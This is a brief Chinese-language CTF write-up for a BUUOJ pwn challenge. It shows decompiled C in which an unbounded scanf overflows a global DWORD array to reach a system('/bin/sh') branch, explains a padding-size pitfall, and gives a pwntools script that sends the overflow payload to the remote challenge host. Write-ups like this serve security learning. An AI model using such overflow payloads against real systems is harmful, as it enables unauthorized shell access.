


# 先说说，真的被坑到了

```c
int __cdecl main(int argc, const char **argv, const char **envp)
{
  int v4; // [esp-14h] [ebp-20h]
  int v5; // [esp-10h] [ebp-1Ch]

  var[13] = 0;
  var[14] = 0;
  init();
  puts("What's your name?");
  __isoc99_scanf("%s", var, v4, v5);
  if ( *(_QWORD *)&var[13] )
  {
    if ( *(_QWORD *)&var[13] == 17LL )
      system("/bin/sh");
    else
      printf(
        "something wrong! val is %d",
        var[0],
        var[1],
        var[2],
        var[3],
        var[4],
        var[5],
        var[6],
        var[7],
        var[8],
        var[9],
        var[10],
        var[11],
        var[12],
        var[13],
        var[14]);
  }
  else
  {
    printf("%s, Welcome!\n", var);
    puts("Try do something~");
  }
  return 0;
}
```

- 可以看到拿到system的条件不难，只需从var\[13]开始读取8个字节的数字即可（qword）
- 但是这里有一个很大的坑！！！

# 坑：

![Pasted image 20260308202552.png](<../pictures/Pasted image 20260308202552.png>)

通过查看bss段，可以发现var是_DWORD的类型，但是我一开始尝试的时候一直都是b'A' * 13
所以一直不能通过
其实应该是b'AAAA' * 13
这样才行。

# exp：

```python
from pwn import *
import struct
import re

context(arch='i386', os='linux')
context.log_level = 'debug'

# p = process('./ciscn')
p = remote('node5.buuoj.cn', 29905)

p.recvuntil(b"What's your name?")

payload = b'aaaa' * 13 + p64(17)

p.send(payload)

p.interactive()

```